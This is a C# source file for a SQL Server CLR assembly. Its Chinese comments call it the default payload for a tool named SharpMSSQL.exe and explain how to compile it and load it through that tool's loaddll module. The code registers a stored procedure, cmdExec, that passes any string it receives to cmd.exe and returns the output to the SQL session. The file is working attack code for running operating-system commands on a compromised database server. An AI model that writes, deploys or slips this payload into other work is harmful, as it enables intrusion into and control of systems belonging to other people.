// Default CLR assembly source for SharpMSSQL.exe -M loaddll
//
// 編譯 (需要 Microsoft.SqlServer.Server.dll;VS 的 SQL Server Database Project 內建):
//   csc /target:library /platform:x64 /out:cmdExec.dll ^
//       /reference:"C:\Program Files (x86)\Microsoft SQL Server\<ver>\SDK\Assemblies\Microsoft.SqlServer.Server.dll" ^
//       cmdExec.cs
//
// 用法:
//   把編出來的 cmdExec.dll 放在 SharpMSSQL.exe 旁邊,
//   或貼 hex 到 Modules/LoadDllModule.cs 的 DefaultCmdExecHex
//
// 類名 / 方法名約定 (LoadDllModule.cs 預期):
//   class  = StoredProcedures
//   method = cmdExec

using System;
using Microsoft.SqlServer.Server;
using System.Data.SqlTypes;
using System.Diagnostics;

public class StoredProcedures
{
    [Microsoft.SqlServer.Server.SqlProcedure]
    public static void cmdExec(SqlString execCommand)
    {
        Process proc = new Process();
        proc.StartInfo.FileName = @"C:\Windows\System32\cmd.exe";
        proc.StartInfo.Arguments = string.Format(@" /C {0}", execCommand);
        proc.StartInfo.UseShellExecute = false;
        proc.StartInfo.RedirectStandardOutput = true;
        proc.Start();

        SqlDataRecord record = new SqlDataRecord(
            new SqlMetaData("output", System.Data.SqlDbType.NVarChar, 4000));
        SqlContext.Pipe.SendResultsStart(record);
        record.SetString(0, proc.StandardOutput.ReadToEnd().ToString());
        SqlContext.Pipe.SendResultsRow(record);
        SqlContext.Pipe.SendResultsEnd();

        proc.WaitForExit();
        proc.Close();
    }
};
